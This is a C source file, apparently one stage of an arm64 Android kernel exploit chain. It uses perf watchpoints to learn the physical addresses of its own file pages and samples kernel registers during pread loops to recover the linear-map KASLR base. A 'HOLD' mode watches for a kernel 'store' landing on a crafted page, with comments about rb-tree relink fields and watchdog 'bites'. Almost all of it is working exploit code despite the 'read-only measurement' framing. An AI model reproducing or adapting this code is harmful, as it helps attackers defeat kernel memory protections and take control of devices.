/*
 * x_census v2 — passive linear-map KASLR (X) measurement, read-only.
 *
 * Plan: docs/analysis/linear-kaslr-measurement-plan.md (stage 2, owner-approved
 * 2026-12-23). No kernel writes: the only kernel interaction is unprivileged
 * perf sampling of this process itself plus pread() of our own file.
 *
 * Phase A (phys discovery): HW watchpoints (PERF_TYPE_BREAKPOINT) on three
 * pages of a MAP_SHARED file mapping (our own census.data). Every trigger
 * records PERF_SAMPLE_PHYS_ADDR = perf_virt_to_phys(data->addr) with
 * data->addr = bp_addr (uapi layout verified against the vendor tree:
 * PHYS_ADDR is the LAST sample field). This yields (file_offset, phys) pairs
 * for the page-cache pages of census.data. (sw events give phys 0 on this
 * kernel — perf_virt_to_phys(data->addr) with addr=0 — and slide_leak indeed
 * ran ip-only on device; breakpoints are the data->addr source.)
 *
 * Phase B (census): a second perf event samples KERNEL registers with
 * PERF_SAMPLE_REGS_INTR (same attr/record shape as the shipping perf_find_task:
 * hdr(8) + ip(8) + abi(8) + 32 regs). During a tight pread() loop over the
 * phase-A file offsets the copy path holds the LINEAR-MAP alias of exactly the
 * pages whose physical address phase A learned, so the host analyzer pins X
 * with exact page matches instead of statistics.
 *
 * Output (stdout): "# PHYS off=… phys=…" deduped pairs, then "# KREG ip …"
 * lines with every register value inside the linear window, then a footer.
 * Host analysis: analyze_x.py.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sched.h>
#include <time.h>
#include <sys/mman.h>
#include <sys/ioctl.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <linux/futex.h>
#include <linux/perf_event.h>

#define LINEAR_LO 0xffffffc000000000ULL
#define LINEAR_HI 0xffffffffc0000000ULL
#define NREGS 32
#define NWATCH 3
#define DATA_FILE "census.data"
#define DATA_PAGES NWATCH

/* uapi perf_event.h does not define these; values per the vendor tree
 * include/linux/hw_breakpoint.h. */
#define HW_BREAKPOINT_W  1
#define HW_BREAKPOINT_R  2
#define HW_BREAKPOINT_RW 3

static long page_sz;

/* Watchpoint: samples every 16th trigger; IP + ADDR + PHYS_ADDR.
 * Record layout: hdr(8) ip(8) addr(8) phys(8) = 32B. */
static int perf_open_watch(void *addr) {
    struct perf_event_attr attr;
    memset(&attr, 0, sizeof(attr));
    attr.size = sizeof(attr);
    attr.type = PERF_TYPE_BREAKPOINT;
    attr.bp_addr = (uint64_t)addr;
    attr.bp_len = 4;
    attr.bp_type = HW_BREAKPOINT_RW;
    attr.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_ADDR | PERF_SAMPLE_PHYS_ADDR;
    /* NOTE: period>1 produced zero records on the device (arm64 4.19 BP
     * quirk, probed with probe_bp); period=1 + user-side throttling works. */
    attr.sample_period = 1;
    attr.exclude_kernel = 1;
    attr.exclude_hv = 1;
    return syscall(__NR_perf_event_open, &attr, 0, -1, -1, PERF_FLAG_FD_CLOEXEC);
}

/* Kernel register sampler: the proven perf_find_task attr shape. */
static int perf_open_kernel_regs(long period) {
    struct perf_event_attr attr;
    memset(&attr, 0, sizeof(attr));
    attr.size = sizeof(attr);
    attr.type = PERF_TYPE_SOFTWARE;
    attr.config = PERF_COUNT_SW_CPU_CLOCK;
    attr.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
    attr.sample_regs_intr = (1ULL << 32) - 1;
    attr.sample_period = period;
    attr.disabled = 1;
    attr.exclude_user = 1;
    attr.exclude_hv = 1;
    attr.exclude_idle = 1;
    return syscall(__NR_perf_event_open, &attr, 0, -1, -1, PERF_FLAG_FD_CLOEXEC);
}

struct ring {
    struct perf_event_mmap_page *meta;
    size_t map_size;
    unsigned char *data;
    size_t data_size;
};

static int ring_init(struct ring *r, int fd, int data_pages) {
    r->map_size = (size_t)page_sz * (1 + data_pages);
    r->meta = mmap(NULL, r->map_size, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (r->meta == MAP_FAILED) return -1;
    r->data = (unsigned char *)r->meta + page_sz;
    r->data_size = (size_t)page_sz * data_pages;
    return 0;
}

static int drain(struct ring *r, unsigned char **out, uint64_t *out_len) {
    uint64_t head = __atomic_load_n(&r->meta->data_head, __ATOMIC_ACQUIRE);
    uint64_t tail = r->meta->data_tail;
    uint64_t avail = head - tail;
    if (avail > r->data_size) avail = r->data_size;
    *out = malloc(avail ? avail : 1);
    if (!*out) return -1;
    for (uint64_t i = 0; i < avail; i++) (*out)[i] = r->data[(tail + i) & (r->data_size - 1)];
    r->meta->data_tail = head;
    *out_len = avail;
    return 0;
}

#define MAX_PAGES 64
struct known_page {
    uint64_t off;
    uint64_t phys;
    int moved;
};
static struct known_page g_pages[MAX_PAGES];
static int g_npages;

/* Record/re-check a (off, phys) observation. Returns 1 when this is a NEW
 * page (caller prints nothing; we print here). A phys change for a known
 * page means the page migrated between phases — the (off, phys) binding that
 * the whole census rests on is broken for it, so flag it and drop it. */
static void page_observe(uint64_t off_page, uint64_t phys_page) {
    for (int i = 0; i < g_npages; i++) {
        if (g_pages[i].off == off_page) {
            if (g_pages[i].phys != phys_page && !g_pages[i].moved) {
                g_pages[i].moved = 1;
                printf("# PHYS-MOVED off=%llx was=%llx now=%llx\n",
                       (unsigned long long)off_page,
                       (unsigned long long)g_pages[i].phys,
                       (unsigned long long)phys_page);
            }
            return;
        }
    }
    if (g_npages < MAX_PAGES) {
        g_pages[g_npages].off = off_page;
        g_pages[g_npages].phys = phys_page;
        g_pages[g_npages].moved = 0;
        printf("# PHYS off=%llx phys=%llx\n",
               (unsigned long long)off_page, (unsigned long long)phys_page);
        g_npages++;
    }
}

/* Phase A parse: hdr(8) ip(8) addr(8) phys(8). */
static void phase_a_parse(unsigned char *buf, uint64_t len, uint64_t map_base) {
    uint64_t off = 0;
    while (off + 8 <= len) {
        uint16_t size; uint32_t type;
        memcpy(&type, buf + off, 4);
        memcpy(&size, buf + off + 6, 2);
        if (size < 8 || off + size > len) break;
        if (type == PERF_RECORD_SAMPLE && size >= 32) {
            uint64_t addr, phys;
            memcpy(&addr, buf + off + 16, 8);
            memcpy(&phys, buf + off + 24, 8);
            if (phys) {
                page_observe((addr - map_base) & ~0xfffULL, phys & ~0xfffULL);
            }
        }
        off += size;
    }
}

/* Phase B parse: hdr(8) ip(8) abi(8) regs[32] (abi 1 or 2). Emit ip plus
 * every reg inside the linear window. */
static void phase_b_parse(unsigned char *buf, uint64_t len, uint64_t *nsamp) {
    uint64_t off = 0;
    while (off + 8 <= len) {
        uint16_t size; uint32_t type;
        memcpy(&type, buf + off, 4);
        memcpy(&size, buf + off + 6, 2);
        if (size < 8 || off + size > len) break;
        if (type == PERF_RECORD_SAMPLE && size >= 8 + 8 + 8 + NREGS * 8) {
            uint64_t ip, abi, vals[NREGS];
            memcpy(&ip, buf + off + 8, 8);
            memcpy(&abi, buf + off + 16, 8);
            (*nsamp)++;
            if (abi == 1 || abi == 2) {
                memcpy(vals, buf + off + 24, NREGS * 8);
                int emit = (ip >= LINEAR_LO && ip < LINEAR_HI);
                for (int i = 0; i < NREGS && !emit; i++)
                    if (vals[i] >= LINEAR_LO && vals[i] < LINEAR_HI) emit = 1;
                if (emit) {
                    printf("# KREG ip=%llx", (unsigned long long)ip);
                    for (int i = 0; i < NREGS; i++)
                        if (vals[i] >= LINEAR_LO && vals[i] < LINEAR_HI)
                            printf(" %llx", (unsigned long long)vals[i]);
                    printf("\n");
                }
            }
        }
        off += size;
    }
}

int main(void) {
    setbuf(stdout, NULL);
    page_sz = sysconf(_SC_PAGESIZE);

    /* Own data file, MAP_SHARED so the watchpoint page is the page-cache page
     * that a later pread() will alias in the kernel copy path. */
    int fddata = open(DATA_FILE, O_RDWR);
    if (fddata < 0) { printf("# open " DATA_FILE " FAILED errno=%d\n", errno); return 1; }
    struct stat st;
    if (fstat(fddata, &st) || st.st_size < (off_t)DATA_PAGES * page_sz) {
        if (ftruncate(fddata, (off_t)DATA_PAGES * page_sz)) {
            printf("# ftruncate FAILED errno=%d\n", errno);
            return 1;
        }
    }
    uint8_t *mp = mmap(NULL, (size_t)DATA_PAGES * page_sz,
                       PROT_READ | PROT_WRITE, MAP_SHARED, fddata, 0);
    if (mp == MAP_FAILED) { printf("# data mmap FAILED errno=%d\n", errno); return 1; }
    /* Pin the pages: migration/compaction between phase A (phys) and phase B
     * (alias) would break the (off, phys) binding the census matches on. */
    if (mlock(mp, (size_t)DATA_PAGES * page_sz)) {
        printf("# mlock FAILED errno=%d (pages unpinned: treat verdict with care)\n", errno);
    } else {
        printf("# mlock ok\n");
    }

    /* One watchpoint event + ring per watched page, plus the kernel-regs
     * sampler. Four rings total. */
    int wfd[NWATCH] = {-1, -1, -1};
    struct ring rings[NWATCH + 1];
    memset(rings, 0, sizeof(rings));
    for (int i = 0; i < NWATCH; i++) {
        wfd[i] = perf_open_watch(mp + (size_t)i * page_sz);
        if (wfd[i] < 0) {
            printf("# watchpoint open FAILED i=%d errno=%d\n", i, errno);
            return 1;
        }
    }
    const int kfd = perf_open_kernel_regs(20000);
    if (kfd < 0) { printf("# kernel sampler open FAILED errno=%d\n", errno); return 1; }
    printf("# mode=watchpoint-phys+kernel-regs\n");

    for (int i = 0; i < NWATCH; i++)
        if (ring_init(&rings[i], wfd[i], 4)) goto mmap_fail;
    if (ring_init(&rings[NWATCH], kfd, 256)) goto mmap_fail;
    for (int i = 0; i < NWATCH; i++) ioctl(wfd[i], PERF_EVENT_IOC_RESET, 0);
    ioctl(kfd, PERF_EVENT_IOC_RESET, 0);
    for (int i = 0; i < NWATCH; i++) ioctl(wfd[i], PERF_EVENT_IOC_ENABLE, 0);
    ioctl(kfd, PERF_EVENT_IOC_ENABLE, 0);

    /* Phase A: touch each watched page periodically; every 16th write samples
     * (ip, addr, phys). A dozen samples per page is plenty. usleep is
     * mandatory: the arm64 debug registers are installed on schedule-in, and
     * sched_yield is a no-op on an idle CPU (probe_bp proved usleep works).
     * v18.13: REVERSE page order — the off=0 page lands with bit16=0 in 12/12
     * rolls (parity gate); making it the LAST allocation of the batch breaks
     * the first-pop bias instead of re-rolling the dice blind. */
    volatile uint32_t *wp = (volatile uint32_t *)mp;
    uint32_t tag = 0;
    long nwrites = 0;
    for (int i = 0; i < 300; i++) {
        for (int p = DATA_PAGES - 1; p >= 0; p--) {
            tag++;
            wp[(p * page_sz / sizeof(uint32_t)) + (tag & 63)] = tag;
        }
        nwrites += DATA_PAGES;
        if (g_npages < DATA_PAGES) {
            for (int r = 0; r < NWATCH; r++) {
                unsigned char *out; uint64_t len;
                if (!drain(&rings[r], &out, &len)) {
                    phase_a_parse(out, len, (uint64_t)mp);
                    free(out);
                }
            }
        }
        if (g_npages >= DATA_PAGES) break;
        usleep(2000);
    }
    for (int r = 0; r < NWATCH; r++) {
        unsigned char *out; uint64_t len;
        if (!drain(&rings[r], &out, &len)) {
            phase_a_parse(out, len, (uint64_t)mp);
            free(out);
        }
        printf("# DBG ring=%d head=%llu\n", r,
               (unsigned long long)rings[r].meta->data_head);
    }
    printf("# DBG writes=%ld\n", nwrites);
    printf("# PHYS done pages=%d\n", g_npages);
    if (g_npages < NWATCH) {
        printf("# too few known pages; aborting before phase B\n");
        return 2;
    }

    /* Phase B: tight pread loop over the learned offsets — the kernel copy
     * path holds the linear alias of exactly those page-cache pages. */
    uint64_t nsamp = 0, klen_seen = 0;
    char pbuf[4096];
    long kreg_iters = 600000L;
    { const char *ki = getenv("KREG_ITERS");
      if (ki) kreg_iters = strtol(ki, 0, 10);
      if (kreg_iters < 0) kreg_iters = 0; }
    for (long i = 0; i < kreg_iters; i++) {
        uint64_t off = g_pages[i % (uint64_t)g_npages].off;
        ssize_t rn = pread(fddata, pbuf, sizeof(pbuf), (off_t)off);
        if (rn < 0) { printf("# pread FAILED errno=%d i=%ld\n", errno, i); return 1; }
        if ((i & 0x3fff) == 0x3fff) {
            unsigned char *out; uint64_t len;
            if (!drain(&rings[NWATCH], &out, &len)) {
                klen_seen += len;
                phase_b_parse(out, len, &nsamp);
                free(out);
            }
        }
    }
    {
        unsigned char *out; uint64_t len;
        if (!drain(&rings[NWATCH], &out, &len)) {
            klen_seen += len;
            phase_b_parse(out, len, &nsamp);
            free(out);
        }
    }
    /* Phase A2: re-observe the watched pages after the pread storm. Any
     * phys change prints PHYS-MOVED and invalidates that page's votes. */
    {
        uint32_t tag2 = 0x1000;
        volatile uint32_t *wp2 = (volatile uint32_t *)mp;
        for (int i = 0; i < 120; i++) {
            for (int p = 0; p < DATA_PAGES; p++) {
                tag2++;
                wp2[(p * page_sz / sizeof(uint32_t)) + (tag2 & 63)] = tag2;
            }
            for (int r = 0; r < NWATCH; r++) {
                unsigned char *out; uint64_t len;
                if (!drain(&rings[r], &out, &len)) {
                    phase_a_parse(out, len, (uint64_t)mp);
                    free(out);
                }
            }
            usleep(2000);
        }
    }
    int nstable = 0;
    for (int i = 0; i < g_npages; i++) if (!g_pages[i].moved) nstable++;
    printf("# PHYS2 stable=%d/%d\n", nstable, g_npages);
    for (int i = 0; i < NWATCH; i++) ioctl(wfd[i], PERF_EVENT_IOC_DISABLE, 0);
    ioctl(kfd, PERF_EVENT_IOC_DISABLE, 0);

    printf("# KREGS done samples=%llu bytes=%llu pages=%d stable=%d\n",
           (unsigned long long)nsamp, (unsigned long long)klen_seen, g_npages, nstable);
    printf("# done\n");
    fflush(stdout);
    /* HOLD mode: stay alive with the pages mlock'd+mapped so the measured phys
     * cannot drift (reclaim/migration) while a gate runs, and msync in a loop
     * so any store that lands in these page-cache pages is persisted to disk
     * within ~200ms and survives a watchdog bite (post-mortem proof of
     * landing). HOLD_SEC=seconds (0/absent = legacy behavior). */
    {
        const char *hold = getenv("HOLD_SEC");
        long hold_sec = hold ? strtol(hold, 0, 10) : 0;
        if (hold_sec > 0) {
            size_t len = (size_t)DATA_PAGES * page_sz;
            long elapsed = 0;
            int nheld_ms = 0;
            /* Landing detector: the holder's mmap aliases the SAME page-cache
             * pages the gate's store reaches through the linear map. Poll the
             * first qword of each page; on change, print + fsync a marker so
             * the proof of landing survives a watchdog bite (~20ms window). */
            unsigned long orig[NWATCH];
            for (int i = 0; i < g_npages && i < NWATCH; i++)
                orig[i] = *(volatile unsigned long *)(mp + (size_t)i * page_sz);
            /* v18.12 lab (post bite#16): deep watches sobre la página craft.
             * El holder clásico solo vigila la qword 0 de cada página, y la
             * única huella ahí (trylock 0→1→0) es efímera. Un walk completado
             * deja huellas PERSISTENTES en la página: rb_leftmost (+0x10),
             * el relink (+0x108) y los rb fields de W0. Vigilarlos con
             * print+fsync por cambio convierte el próximo gate en un
             * experimento decidible post-mortem. */
            static const struct { long off; const char *name; } DEEP[] = {
                {0x010, "leftmost"},
                {0x108, "relink"},
                {0x300, "w0_pc"},
                {0x310, "w0_left"},
                {0x318, "w0_pipc"},
                {0x328, "w0_pileft"},
            };
            const int ndeep = (int) (sizeof(DEEP) / sizeof(DEEP[0]));
            unsigned long dorig[8];
            for (int i = 0; i < ndeep; i++)
                dorig[i] = *(volatile unsigned long *)(mp + DEEP[i].off);
            printf("# HOLD start sec=%ld orig", hold_sec);
            for (int i = 0; i < g_npages && i < NWATCH; i++)
                printf(" p%d=%016lx", i, orig[i]);
            printf("\n");
            fflush(stdout);
            while (elapsed < hold_sec) {
                for (int i = 0; i < g_npages && i < NWATCH; i++) {
                    unsigned long cur =
                        *(volatile unsigned long *)(mp + (size_t)i * page_sz);
                    if (cur != orig[i]) {
                        printf("# LANDED page=%d off=%#lx value=%016lx "
                               "elapsed=%lds\n", i, (unsigned long)i * page_sz,
                               cur, elapsed);
                        fflush(stdout);
                        fsync(fileno(stdout));
                    }
                }
                for (int i = 0; i < ndeep; i++) {
                    unsigned long cur =
                        *(volatile unsigned long *)(mp + DEEP[i].off);
                    if (cur != dorig[i]) {
                        printf("# WCHANGE off=%#lx name=%s was=%016lx "
                               "now=%016lx elapsed=%lds\n", DEEP[i].off,
                               DEEP[i].name, dorig[i], cur, elapsed);
                        fflush(stdout);
                        fsync(fileno(stdout));
                        dorig[i] = cur;
                    }
                }
                if (msync(mp, len, MS_SYNC)) {
                    printf("# msync FAILED errno=%d\n", errno);
                    fflush(stdout);
                }
                usleep(20000);
                if (++nheld_ms >= 50) { elapsed++; nheld_ms = 0; }
            }
            printf("# HOLD done\n");
            fflush(stdout);
        }
    }
    for (int i = 0; i < NWATCH; i++) munmap(rings[i].meta, rings[i].map_size);
    munmap(rings[NWATCH].meta, rings[NWATCH].map_size);
    munmap(mp, (size_t)DATA_PAGES * page_sz);
    for (int i = 0; i < NWATCH; i++) close(wfd[i]);
    close(kfd);
    close(fddata);
    return 0;

mmap_fail:
    printf("# mmap FAILED errno=%d\n", errno);
    return 1;
}
